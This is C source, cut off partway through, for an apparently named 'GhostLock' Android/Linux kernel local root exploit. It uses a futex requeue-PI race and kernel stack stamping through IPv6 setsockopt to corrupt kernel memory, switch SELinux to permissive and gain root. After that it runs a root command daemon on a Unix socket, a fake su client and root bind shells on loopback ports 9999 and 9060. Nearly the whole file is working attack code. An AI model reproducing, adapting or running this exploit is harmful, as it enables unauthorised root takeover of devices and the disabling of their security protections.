#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <netinet/in.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stddef.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <dirent.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/select.h>
#include <sys/wait.h>
#include <termios.h>
#include <time.h>
#include <unistd.h>

#include "gl_profile.h"

static struct gl_profile g_profile;

#define INIT_TASK (g_profile.init_task)
#define PI_TASK (g_profile.pi_task)
#define INIT_TASK_TASKS (INIT_TASK + g_profile.task_tasks_off)
#define TASK_TASKS_OFF (g_profile.task_tasks_off)
#define TASK_REAL_CRED_OFF (g_profile.task_real_cred_off)
#define TASK_CRED_OFF (g_profile.task_cred_off)
#define TASK_COMM_OFF (g_profile.task_comm_off)
#define ASHMEM_MISC_FOPS (g_profile.ashmem_misc_fops)
#define ASHMEM_FOPS (g_profile.ashmem_fops)
#define TARGET_MISC_FOPS (g_profile.target_misc_fops ? g_profile.target_misc_fops : ASHMEM_MISC_FOPS)
#define TARGET_DEVICE (g_profile.target_device[0] ? g_profile.target_device : "/dev/ashmem")
#define CONFIGFS_READ_FILE (g_profile.configfs_read_file)
#define CONFIGFS_WRITE_FILE (g_profile.configfs_write_file)
#define ASHMEM_NAME_LEN 256
#define ASHMEM_NAME_PREFIX_LEN 11u
#define __ASHMEMIOC 0x77
#define ASHMEM_SET_NAME _IOW(__ASHMEMIOC, 1, char[ASHMEM_NAME_LEN])
#define PAYLOAD_LEN 0x120
#define WAITER_CORE (g_profile.waiter_core)
#define CONSUMER_CORE (g_profile.consumer_core)
#define CONSUMER_DELAY_US (g_profile.consumer_delay_us)
#define ROOT_SOCK_NAME "ghostlock_root"
#define BIND_SHELL_PORT 9999
#define LM_SHELL_PORT 9060

static int selinux_is_permissive(void);

#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif
#define GROUP_SOURCE_REQ_LEN 0x104

static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_tid, waiter_ready, waiter_waiting, owner_started;
static atomic_int consumer_go, consumer_done, consumer_launch;
static atomic_int stamp_done __attribute__((unused));
static atomic_int stamp_phase;    /* 0=Phase A (prime safe_parent), 1=Phase B (selinux) */
static atomic_int phase_b_active; /* 1 when stamp buffer has Phase B payload */
static atomic_int stamp_pause;    /* consumer sets 1 to pause setsockopt loop */
static atomic_int stamp_paused;   /* waiter sets 1 when paused after last setsockopt */
static uint8_t payload[PAYLOAD_LEN];
static uint8_t stamp_buf[GROUP_SOURCE_REQ_LEN] __attribute__((aligned(4)));
static int stamp_delta;           /* byte offset of waiter within stamp_buf */
static int stamp_sock = -1;
static int g_stamp_test = 0;
static int g_selinux_only = 0;
static int root_listener = -1;
static char **g_argv;
static int g_tries = 1;
static const char *g_exec_script = NULL;

struct local_sched_attr {
    uint32_t size, policy;
    uint64_t flags;
    int32_t nice;
    uint32_t priority;
    uint64_t runtime, deadline, period;
};

static void pin_core(unsigned core) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(core, &set);
    syscall(__NR_sched_setaffinity, 0, sizeof(set), &set);
}

static long set_nice(int tid, int nice) {
    struct local_sched_attr a;
    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.policy = SCHED_BATCH;
    a.nice = nice;
    return syscall(__NR_sched_setattr, tid, &a, 0);
}

static void put_a32(unsigned off, uint32_t value) {
    *(uint32_t *)(payload + off) = value;
}

static int prepare_stack_stamp(void) {
    int type, proto;
    switch (g_profile.stamp_socket_kind) {
    case 1:
        type = SOCK_STREAM;
        proto = 0;
        break;
    case 2:
        type = SOCK_RAW;
        proto = IPPROTO_RAW;
        break;
    default:
        type = SOCK_DGRAM;
        proto = 0;
        break;
    }
    stamp_sock = socket(AF_INET6, type, proto);
    if (stamp_sock < 0)
        return 0;
    dprintf(2, "[stamp] socket kind=%u fd=%d copy_depth=%#x waiter_depth=%#x delta=%d\n",
            g_profile.stamp_socket_kind, stamp_sock, g_profile.stamp_copy_depth,
            g_profile.stamp_waiter_depth,
            (int)((int)g_profile.stamp_waiter_depth - (int)g_profile.stamp_copy_depth));
    return 1;
}

static void stamp_stack(void) {
    memset(stamp_buf, 0, sizeof(stamp_buf));

    stamp_delta = (int)g_profile.stamp_waiter_depth - (int)g_profile.stamp_copy_depth;
    unsigned covered = 0;
    for (int k = 0; k < (int)sizeof(stamp_buf); k++) {
        int j = k + stamp_delta;
        if (j >= 0 && j < 0x24) {
            stamp_buf[k] = payload[j];
            covered++;
        }
    }
    int abs_d = stamp_delta < 0 ? -stamp_delta : stamp_delta;

    if (g_selinux_only) {
        /* TWO-PHASE APPROACH for selinux-only mode:
         * Phase A: rb_left = safe_parent (0xc1000000). rb_erase writes
         *   *(safe_parent) = safe_parent|1 = 0xc1000001. This makes
         *   *(safe_parent) ODD → rb_is_black(safe_parent) = true.
         * Phase B: rb_left = selinux_state. rb_erase writes
         *   *(selinux_state) = 0xc1000001 → enforcing = 0.
         * setsockopt runs continuously. The setsockopt/rb_insert race
         * makes __rb_insert read parent = safe_parent. After Phase A,
         * *(safe_parent) is BLACK → __rb_insert exits immediately. SAFE. */
        uint32_t safe_parent = g_profile.selinux_safe_parent;
        *(uint32_t *)(stamp_buf + abs_d + 8) = safe_parent; /* Phase A: target = safe_parent */
        dprintf(2, "[stamp] TWO-PHASE: A=0x%08x (prime safe_parent), B=0x%08x (selinux)\n",
                safe_parent, g_profile.selinux_enforcing);
        dprintf(2, "[stamp] lock_A=0x%08x (init_task+0x5b0), lock_B=0x%08x (init_task+0x5c4)\n",
                INIT_TASK + 0x5b0, INIT_TASK + 0x5c4);
    }

    dprintf(2, "[stamp] copy armed delta=%d covered=%u (%s)\n", stamp_delta, covered,
            stamp_delta > 0 ? "tree_entry out of reach" : "full waiter image");
    dprintf(2, "[stamp] waiter in buf at byte %d, payload dump:\n", abs_d);
    dprintf(2, "[stamp]   rb_parent_color = %02x%02x%02x%02x\n",
            stamp_buf[abs_d+3], stamp_buf[abs_d+2], stamp_buf[abs_d+1], stamp_buf[abs_d+0]);
    dprintf(2, "[stamp]   rb_right        = %02x%02x%02x%02x\n",
            stamp_buf[abs_d+7], stamp_buf[abs_d+6], stamp_buf[abs_d+5], stamp_buf[abs_d+4]);
    dprintf(2, "[stamp]   rb_left(target) = %02x%02x%02x%02x\n",
            stamp_buf[abs_d+11], stamp_buf[abs_d+10], stamp_buf[abs_d+9], stamp_buf[abs_d+8]);
    dprintf(2, "[stamp]   lock            = %02x%02x%02x%02x\n",
            stamp_buf[abs_d+31], stamp_buf[abs_d+30], stamp_buf[abs_d+29], stamp_buf[abs_d+28]);
    dprintf(2, "[stamp]   prio            = %02x%02x%02x%02x\n",
            stamp_buf[abs_d+35], stamp_buf[abs_d+34], stamp_buf[abs_d+33], stamp_buf[abs_d+32]);
    fsync(2);
    /* Prime: stamp the kernel stack BEFORE releasing the consumer.
     * Without this, there is a race: the consumer may call set_nice
     * before the first setsockopt, so the kernel reads stale futex
     * data from the waiter position instead of our controlled stamp. */
    for (int prime = 0; prime < 20; prime++)
        setsockopt(stamp_sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                   stamp_buf, sizeof(stamp_buf));

    dprintf(2, "[stamp] signaling consumer_go, waiting for consumer_launch...\n");
    fsync(2);
    atomic_store(&consumer_go, 1);
    while (!atomic_load(&consumer_launch))
        __asm__ volatile("yield" ::: "memory");

    /* Infinite setsockopt loop — stamp runs continuously.
     * stamp_pause: consumer pauses the loop for Phase B set_nice to
     * eliminate the rb_insert race. The pause lasts only ~20µs (chain
     * walk duration). IRQ risk is <0.2% (timer at 100Hz = 10ms period). */
    for (;;) {
        if (atomic_load(&stamp_pause)) {
            atomic_store(&stamp_paused, 1);
            while (atomic_load(&stamp_pause))
                __asm__ volatile("yield" ::: "memory");
            atomic_store(&stamp_paused, 0);
        }
        setsockopt(stamp_sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                   stamp_buf, sizeof(stamp_buf));
        if (g_selinux_only && atomic_load(&stamp_phase) == 1 &&
            !atomic_load(&phase_b_active)) {
            int abs_d2 = stamp_delta < 0 ? -stamp_delta : stamp_delta;
            *(uint32_t *)(stamp_buf + abs_d2 + 8) = g_profile.selinux_enforcing;
            *(uint32_t *)(stamp_buf + abs_d2 + 0x1c) = INIT_TASK + 0x5c4;
            atomic_store(&phase_b_active, 1);
        }
    }
}

static void *waiter_fn(void *unused) {
    (void)unused;
    pin_core(WAITER_CORE);
    int tid = (int)syscall(__NR_gettid);
    atomic_store(&waiter_tid, tid);
    if (syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0)) {
        dprintf(2, "[w] LOCK_PI(chain) errno=%d\n", errno);
        return NULL;
    }
    atomic_store(&waiter_ready, 1);
    while (!atomic_load(&owner_started))
        usleep(1000);
    struct timespec timeout;
    syscall(__NR_clock_gettime, CLOCK_MONOTONIC, &timeout);
    timeout.tv_sec += 5;
    atomic_store(&waiter_waiting, 1);
    dprintf(2, "[w] WAIT_REQUEUE_PI\n");
    syscall(__NR_futex, &f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
    dprintf(2, "[w] returned errno=%d; stamping\n", errno);
    fsync(2);
    syscall(__NR_futex, &f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    dprintf(2, "[w] UNLOCK_PI done; calling stamp_stack\n");
    fsync(2);
    stamp_stack();
    return NULL;
}

static void *owner_fn(void *unused) {
    (void)unused;
    if (syscall(__NR_futex, &f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0)) {
        dprintf(2, "[o] LOCK_PI(target) errno=%d\n", errno);
        return NULL;
    }
    while (!atomic_load(&waiter_ready))
        usleep(1000);
    atomic_store(&owner_started, 1);
    dprintf(2, "[o] LOCK_PI(chain)\n");
    syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    for (;;)
        sleep(60);
}

static void *consumer_fn(void *unused) {
    (void)unused;
    pin_core(CONSUMER_CORE);
    int tid;
    while (!(tid = atomic_load(&waiter_tid)))
        usleep(1000);
    while (!atomic_load(&consumer_go)) {
    }
    dprintf(2, "[c] sched_setattr trigger tid=%d\n", tid);
    fsync(2);
    errno = 0;
    atomic_store(&consumer_launch, 1);
    usleep(CONSUMER_DELAY_US);
    if (g_stamp_test) {
        dprintf(2, "[c] STAMP-TEST: skipping set_nice, sleeping 2s\n");
        fsync(2);
        usleep(2000000);
        dprintf(2, "[c] STAMP-TEST: waiter survived setsockopt loop\n");
        fsync(2);
    } else if (g_selinux_only) {
        /* Single-use per boot: re-running after success crashes because
         * init_task+0x5c8 retains a stale waiter stack pointer from the
         * previous run. rt_mutex_enqueue dereferences it → kernel panic. */
        {
            int efd = open("/sys/fs/selinux/enforce", O_RDONLY);
            if (efd >= 0) {
                char ec = '?';
                read(efd, &ec, 1);
                close(efd);
                if (ec == '0') {
                    dprintf(2, "[c] SELinux already permissive, nothing to do\n");
                    fsync(2);
                    atomic_store(&consumer_done, 1);
                    return NULL;
                }
            }
        }
        struct timespec t0, t1;
        long elapsed_ns;

        /* ---- PHASE A: prime safe_parent with BLACK bit ---- */
        dprintf(2, "[c] PHASE A: set_nice(19) → prime safe_parent\n");
        fsync(2);
        errno = 0;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        long retA = set_nice(tid, 19);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        elapsed_ns = (t1.tv_sec - t0.tv_sec) * 1000000000L + (t1.tv_nsec - t0.tv_nsec);
        dprintf(2, "[c] PHASE A: ret=%ld errno=%d elapsed=%ld ns\n", retA, errno, elapsed_ns);
        fsync(2);

        /* Signal stamp thread to switch to Phase B payload */
        atomic_store(&stamp_phase, 1);
        while (!atomic_load(&phase_b_active))
            __asm__ volatile("yield" ::: "memory");
        /* Wait for many setsockopt iterations to fully stamp Phase B data */
        usleep(50000);

        /* Check if chain walk actually happened by trying an access test */
        {
            int tfd = open("/proc/1/maps", O_RDONLY);
            dprintf(2, "[c] AFTER-A: open(/proc/1/maps) = %d errno=%d\n", tfd, tfd<0?errno:0);
            if (tfd >= 0) close(tfd);
        }
        fsync(2);

        /* ---- PHASE B: write to selinux_state ---- */
        /* Pause setsockopt to eliminate rb_insert race.
         * The last setsockopt just stamped Phase B data.
         * Chain walk takes ~20µs; IRQ probability <0.2% at 100Hz. */
        atomic_store(&stamp_pause, 1);
        while (!atomic_load(&stamp_paused))
            __asm__ volatile("yield" ::: "memory");
        dprintf(2, "[c] PHASE B: stamp paused, set_nice(0) → disable SELinux\n");
        fsync(2);
        errno = 0;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        long retB = set_nice(tid, 0);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        elapsed_ns = (t1.tv_sec - t0.tv_sec) * 1000000000L + (t1.tv_nsec - t0.tv_nsec);
        dprintf(2, "[c] PHASE B: ret=%ld errno=%d elapsed=%ld ns\n", retB, errno, elapsed_ns);
        atomic_store(&stamp_pause, 0);
        fsync(2);

        /* Check SELinux state */
        {
            int efd = open("/sys/fs/selinux/enforce", O_RDONLY);
            if (efd >= 0) {
                char ec = '?';
                read(efd, &ec, 1);
                close(efd);
                dprintf(2, "[c] /sys/fs/selinux/enforce = '%c'\n", ec);
            }
        }
        /* Direct access test */
        {
            int tfd;
            tfd = open("/dev/ashmem", O_RDWR);
            dprintf(2, "[c] SETEST: open(/dev/ashmem) = %d errno=%d\n", tfd, tfd<0?errno:0);
            if (tfd >= 0) close(tfd);
            tfd = open("/proc/1/maps", O_RDONLY);
            dprintf(2, "[c] SETEST: open(/proc/1/maps) = %d errno=%d\n", tfd, tfd<0?errno:0);
            if (tfd >= 0) close(tfd);
        }
        fsync(2);
        usleep(60000);
    } else {
        /* TWO-PHASE full exploit diagnostic.
         * Phase A: stamp has prio=139. set_nice(19) → task prio=139.
         *   rt_mutex_adjust_pi: 139==139 → exit early. No chain walk.
         *   This confirms stamp/pi_blocked_on setup works.
         * Phase B: set_nice(0) → task prio=120. Stamp still has prio=139.
         *   rt_mutex_adjust_pi: 139!=120 → chain walk triggered.
         *   rb_erase writes to TARGET_MISC_FOPS. */
        struct timespec t0, t1;
        long elapsed_ns;

        if (getenv("GL_ROOT_NOOP")) {
            dprintf(2, "[c] ROOT NOOP — skipping set_nice (heap spray + stamp only)\n");
            fsync(2);
            usleep(2000000);
            dprintf(2, "[c] ROOT NOOP — survived 2s, stamp loop running OK\n");
            fsync(2);
            atomic_store(&consumer_done, 1);
            return NULL;
        }

        /* ---- PHASE A: safe, prio match, no chain walk ----
         * NEVER pause the setsockopt loop during Phase A.
         * With matching prio (139) the chain walk is skipped so there is
         * no rb_insert race to worry about. Keeping setsockopt running
         * re-stamps the kernel stack every ~2µs, which eliminates the
         * interrupt-corruption window that caused intermittent crashes. */
        usleep(500);
        dprintf(2, "[c] ROOT PHASE A: stamp RUNNING, set_nice(19) [safe: prio match]\n");
        fsync(2);
        errno = 0;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        long retA = set_nice(tid, 19);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        elapsed_ns = (t1.tv_sec - t0.tv_sec) * 1000000000L + (t1.tv_nsec - t0.tv_nsec);
        dprintf(2, "[c] ROOT PHASE A: ret=%ld errno=%d elapsed=%ld ns\n", retA, errno, elapsed_ns);
        fsync(2);

        if (getenv("GL_ROOT_PHASE_A_ONLY")) {
            dprintf(2, "[c] PHASE A ONLY — stopping (no chain walk)\n");
            fsync(2);
            atomic_store(&consumer_done, 1);
            return NULL;
        }

        usleep(50000); /* let stamp re-arm with a few setsockopt cycles */

        /* ---- PHASE B: triggers chain walk ---- */
        atomic_store(&stamp_pause, 1);
        while (!atomic_load(&stamp_paused))
            __asm__ volatile("yield" ::: "memory");
        dprintf(2, "[c] ROOT PHASE B: stamp paused, set_nice(0) [chain walk]\n");
        fsync(2);
        errno = 0;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        long retB = set_nice(tid, 0);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        elapsed_ns = (t1.tv_sec - t0.tv_sec) * 1000000000L + (t1.tv_nsec - t0.tv_nsec);
        dprintf(2, "[c] ROOT PHASE B: ret=%ld errno=%d elapsed=%ld ns\n", retB, errno, elapsed_ns);
        atomic_store(&stamp_pause, 0);
        fsync(2);
        usleep(60000);
        dprintf(2, "[c] ROOT: both phases done\n");
    }
    atomic_store(&consumer_done, 1);
    return NULL;
}

#define GL_SHELL_MAGIC "\x01GLSHELL"
#define GL_SHELL_MAGIC_LEN 8

static int root_connect(void) {
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path + 1, ROOT_SOCK_NAME, sizeof(ROOT_SOCK_NAME) - 1);
    socklen_t salen =
        (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + sizeof(ROOT_SOCK_NAME) - 1);
    if (fd < 0 || connect(fd, (struct sockaddr *)&sa, salen) < 0) {
        if (fd >= 0)
            close(fd);
        return -1;
    }
    return fd;
}

static int send_with_fds(int sock, const void *data, size_t len, const int *fds, int nfds) {
    struct msghdr msg;
    struct iovec iov;
    char control[CMSG_SPACE(sizeof(int) * 3)];
    memset(&msg, 0, sizeof(msg));
    memset(control, 0, sizeof(control));
    iov.iov_base = (void *)data;
    iov.iov_len = len;
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    if (nfds > 0) {
        msg.msg_control = control;
        msg.msg_controllen = CMSG_SPACE(sizeof(int) * nfds);
        struct cmsghdr *cmsg = CMSG_FIRSTHDR(&msg);
        cmsg->cmsg_level = SOL_SOCKET;
        cmsg->cmsg_type = SCM_RIGHTS;
        cmsg->cmsg_len = CMSG_LEN(sizeof(int) * nfds);
        memcpy(CMSG_DATA(cmsg), fds, sizeof(int) * nfds);
    }
    return sendmsg(sock, &msg, 0) >= 0;
}

static ssize_t recv_with_fds(int sock, void *data, size_t len, int *fds, int *nfds) {
    struct msghdr msg;
    struct iovec iov;
    char control[CMSG_SPACE(sizeof(int) * 3)];
    memset(&msg, 0, sizeof(msg));
    iov.iov_base = data;
    iov.iov_len = len;
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);
    *nfds = 0;
    ssize_t n = recvmsg(sock, &msg, 0);
    if (n < 0)
        return n;
    for (struct cmsghdr *cmsg = CMSG_FIRSTHDR(&msg); cmsg; cmsg = CMSG_NXTHDR(&msg, cmsg)) {
        if (cmsg->cmsg_level == SOL_SOCKET && cmsg->cmsg_type == SCM_RIGHTS) {
            int count = (cmsg->cmsg_len - CMSG_LEN(0)) / sizeof(int);
            if (count > 3)
                count = 3;
            memcpy(fds, CMSG_DATA(cmsg), sizeof(int) * count);
            *nfds = count;
        }
    }
    return n;
}

static int root_client(int argc, char **argv) {
    int fd = root_connect();
    if (fd < 0) {
        dprintf(2, "connect @%s failed: %s\n", ROOT_SOCK_NAME, strerror(errno));
        return 1;
    }
    for (int i = 2; i < argc; i++) {
        if (i != 2)
            write(fd, " ", 1);
        write(fd, argv[i], strlen(argv[i]));
    }
    write(fd, "\n", 1);
    shutdown(fd, SHUT_WR);
    char buf[4096];
    ssize_t n;
    while ((n = read(fd, buf, sizeof(buf))) > 0)
        write(1, buf, (size_t)n);
    close(fd);
    return 0;
}

static int su_main(int argc, char **argv) {
    const char *cmd = NULL;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "-c") && i + 1 < argc) {
            cmd = argv[i + 1];
            break;
        }
        if (!strcmp(argv[i], "-") || !strcmp(argv[i], "-l") || !strcmp(argv[i], "root") ||
            !strcmp(argv[i], "0") || !strcmp(argv[i], "--login"))
            continue;
        if (argv[i][0] != '-') {
            cmd = argv[i];
            break;
        }
    }
    int fd = root_connect();
    if (fd < 0) {
        dprintf(2, "su: GhostLock root daemon not running\n");
        return 1;
    }
    if (cmd) {
        write(fd, cmd, strlen(cmd));
        write(fd, "\n", 1);
        shutdown(fd, SHUT_WR);
        char buf[4096];
        ssize_t n;
        while ((n = read(fd, buf, sizeof(buf))) > 0)
            write(1, buf, (size_t)n);
        close(fd);
        return 0;
    }

    char req[GL_SHELL_MAGIC_LEN + 4096];
    memcpy(req, GL_SHELL_MAGIC, GL_SHELL_MAGIC_LEN);
    size_t reqlen = GL_SHELL_MAGIC_LEN;
    if (getcwd(req + reqlen, sizeof(req) - reqlen))
        reqlen += strlen(req + reqlen);

    int master = posix_openpt(O_RDWR | O_NOCTTY);
    int slave = -1;
    if (master >= 0 && grantpt(master) == 0 && unlockpt(master) == 0) {
        char *sn = ptsname(master);
        if (sn)
            slave = open(sn, O_RDWR | O_NOCTTY);
    }
    if (slave < 0) {
        if (master >= 0)
            close(master);
        int fds[3] = {0, 1, 2};
        if (!send_with_fds(fd, req, reqlen, fds, 3)) {
            dprintf(2, "su: shell request failed: %s\n", strerror(errno));
            close(fd);
            return 1;
        }
        char b;
        while (read(fd, &b, 1) > 0) {
        }
        close(fd);
        return 0;
    }

    struct winsize ws;
    if (ioctl(0, TIOCGWINSZ, &ws) == 0)
        ioctl(slave, TIOCSWINSZ, &ws);
    struct termios oldt;
    int raw = 0;
    if (tcgetattr(0, &oldt) == 0) {
        struct termios rawt = oldt;
        cfmakeraw(&rawt);
        raw = tcsetattr(0, TCSANOW, &rawt) == 0;
    }

    int sfds[3] = {slave, slave, slave};
    if (!send_with_fds(fd, req, reqlen, sfds, 3)) {
        dprintf(2, "su: shell request failed: %s\n", strerror(errno));
        if (raw)
            tcsetattr(0, TCSANOW, &oldt);
        close(slave);
        close(master);
        close(fd);
        return 1;
    }
    close(slave);

    for (;;) {
        fd_set rf;
        FD_ZERO(&rf);
        FD_SET(0, &rf);
        FD_SET(master, &rf);
        FD_SET(fd, &rf);
        int mx = master > fd ? master : fd;
        if (select(mx + 1, &rf, NULL, NULL, NULL) < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        char buf[4096];
        ssize_t n;
        if (FD_ISSET(0, &rf)) {
            n = read(0, buf, sizeof(buf));
            if (n <= 0 || write(master, buf, (size_t)n) < 0)
                break;
        }
        if (FD_ISSET(master, &rf)) {
            n = read(master, buf, sizeof(buf));
            if (n <= 0)
                break;
            write(1, buf, (size_t)n);
        }
        if (FD_ISSET(fd, &rf)) {
            n = read(fd, buf, sizeof(buf));
            if (n <= 0)
                break;
        }
    }

    if (raw)
        tcsetattr(0, TCSANOW, &oldt);
    close(master);
    close(fd);
    return 0;
}

static int prepare_root_listener(void) {
    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path + 1, ROOT_SOCK_NAME, sizeof(ROOT_SOCK_NAME) - 1);
    socklen_t salen =
        (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + sizeof(ROOT_SOCK_NAME) - 1);
    if (s < 0 || bind(s, (struct sockaddr *)&sa, salen) < 0 || listen(s, 4) < 0) {
        dprintf(2, "[-] root listener setup failed errno=%d\n", errno);
        if (s >= 0)
            close(s);
        return 0;
    }
    root_listener = s;
    dprintf(2, "[root] pre-bound command socket fd=%d\n", root_listener);
    fsync(2);
    return 1;
}

static void set_root_env(void) {
    setenv("PATH",
           "/sbin:/system/sbin:/system/bin:/system/xbin:/vendor/bin:/vendor/xbin:/data/local/tmp",
           1);
    setenv("HOME", "/data/local/tmp", 1);
    setenv("USER", "root", 1);
    setenv("LOGNAME", "root", 1);
    setenv("SHELL", "/system/bin/sh", 1);
    setenv("PS1", "kara:${PWD} # ", 1);
}

static void serve_shell(int client, const int *fds, int nfds, const char *cwd) {
    pid_t p = fork();
    if (p == 0) {
        setsid();
        for (int i = 0; i < nfds && i < 3; i++)
            dup2(fds[i], i);
        for (int i = 0; i < nfds; i++)
            if (fds[i] > 2)
                close(fds[i]);
        ioctl(0, TIOCSCTTY, 0);
        set_root_env();
        if (cwd && cwd[0] == '/' && chdir(cwd) == 0)
            setenv("PWD", cwd, 1);
        else if (chdir("/") == 0)
            setenv("PWD", "/", 1);
        execl("/system/bin/sh", "sh", (char *)NULL);
        _exit(127);
    }
    for (int i = 0; i < nfds; i++)
        close(fds[i]);
    close(client);
}

static void serve_command(int client, const char *cmd, const char *cwd) {
    pid_t p = fork();
    if (p == 0) {
        dup2(client, 0);
        dup2(client, 1);
        dup2(client, 2);
        if (client > 2)
            close(client);
        set_root_env();
        if (!(cwd && cwd[0] == '/' && chdir(cwd) == 0))
            chdir("/");
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    close(client);
}

static void root_server(void) {
    int s = root_listener;
    if (s < 0)
        _exit(111);
    signal(SIGCHLD, SIG_IGN);
    for (;;) {
        int c = accept(s, NULL, NULL);
        if (c < 0)
            continue;
        char buf[4096];
        int fds[3];
        int nfds = 0;
        ssize_t n = recv_with_fds(c, buf, sizeof(buf) - 1, fds, &nfds);
        if (n <= 0) {
            close(c);
            continue;
        }
        buf[n] = 0;
        if (nfds > 0 && n >= GL_SHELL_MAGIC_LEN && !memcmp(buf, GL_SHELL_MAGIC, GL_SHELL_MAGIC_LEN)) {
            const char *cwd = (n > GL_SHELL_MAGIC_LEN && buf[GL_SHELL_MAGIC_LEN])
                                  ? buf + GL_SHELL_MAGIC_LEN
                                  : NULL;
            serve_shell(c, fds, nfds, cwd);
        } else {
            serve_command(c, buf, NULL);
        }
    }
}

static int make_bind_listener(int port) {
    int ls = socket(AF_INET, SOCK_STREAM, 0);
    if (ls < 0)
        return -1;
    int one = 1;
    setsockopt(ls, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(port);
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(ls, (struct sockaddr *)&a, sizeof(a)) != 0 || listen(ls, 4) != 0) {
        close(ls);
        return -1;
    }
    return ls;
}

static int open_pty_master(char *slave, size_t slave_len) {
    int master = posix_openpt(O_RDWR | O_NOCTTY);
    if (master < 0)
        return -1;
    if (grantpt(master) != 0 || unlockpt(master) != 0) {
        close(master);
        return -1;
    }
    if (ptsname_r(master, slave, slave_len) != 0) {
        close(master);
        return -1;
    }
    struct winsize ws;
    memset(&ws, 0, sizeof(ws));
    ws.ws_row = 24;
    ws.ws_col = 80;
    ioctl(master, TIOCSWINSZ, &ws);
    return master;
}

static void pump_pty(int sock, int master) {
    char buf[4096];
    for (;;) {
        struct pollfd p[2];
        p[0].fd = sock;
        p[0].events = POLLIN;
        p[0].revents = 0;
        p[1].fd = master;
        p[1].events = POLLIN;
        p[1].revents = 0;
        if (poll(p, 2, -1) < 0) {
            if (errno == EINTR)
                continue;
            return;
        }
        if (p[0].revents & POLLIN) {
            ssize_t n = read(sock, buf, sizeof(buf));
            if (n <= 0 || write(master, buf, (size_t)n) < 0)
                return;
        }
        if (p[1].revents & POLLIN) {
            ssize_t n = read(master, buf, sizeof(buf));
            if (n <= 0 || write(sock, buf, (size_t)n) < 0)
                return;
        }
        if ((p[0].revents | p[1].revents) & (POLLHUP | POLLERR | POLLNVAL))
            return;
    }
}

static void serve_bind_client_raw(int cs) {
    dup2(cs, 0);
    dup2(cs, 1);
    dup2(cs, 2);
    if (cs > 2)
        close(cs);
    set_root_env();
    execl("/system/bin/sh", "sh", (char *)NULL);
    _exit(127);
}

static void serve_bind_client(int cs) {
    char slave_name[128];
    int master = open_pty_master(slave_name, sizeof(slave_name));
    if (master < 0) {
        serve_bind_client_raw(cs);
        return;
    }
    signal(SIGCHLD, SIG_DFL);
    pid_t pid = fork();
    if (pid == 0) {
        setsid();
        int slave = open(slave_name, O_RDWR | O_NOCTTY);
        if (slave < 0)
            _exit(126);
        ioctl(slave, TIOCSCTTY, 0);
        dup2(slave, 0);
        dup2(slave, 1);
        dup2(slave, 2);
        if (slave > 2)
            close(slave);
        close(master);
        close(cs);
        set_root_env();
        setenv("TERM", "xterm-256color", 0);
        execl("/system/bin/sh", "sh", "-i", (char *)NULL);
        _exit(127);
    }
    if (pid > 0) {
        pump_pty(cs, master);
        kill(pid, SIGHUP);
        while (waitpid(pid, NULL, 0) < 0 && errno == EINTR) {
        }
    }
    close(master);
}

static int selinux_is_permissive(void) {
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (fd < 0)
        return 1;
    char c = '1';
    if (read(fd, &c, 1) < 0)
        c = '1';
    close(fd);
    return c == '0';
}

static void bind_shell_server(void) {
    for (int i = 0; i < 200 && !selinux_is_permissive(); i++)
        usleep(50000);
    int ls_pty = make_bind_listener(BIND_SHELL_PORT);
    int ls_lm = make_bind_listener(LM_SHELL_PORT);
    if (ls_pty < 0 && ls_lm < 0)
        return;
    signal(SIGCHLD, SIG_IGN);
    for (;;) {
        struct pollfd pf[2];
        pf[0].fd = ls_pty;
        pf[0].events = POLLIN;
        pf[0].revents = 0;
        pf[1].fd = ls_lm;
        pf[1].events = POLLIN;
        pf[1].revents = 0;
        if (poll(pf, 2, -1) <= 0)
            continue;
        for (int k = 0; k < 2; k++) {
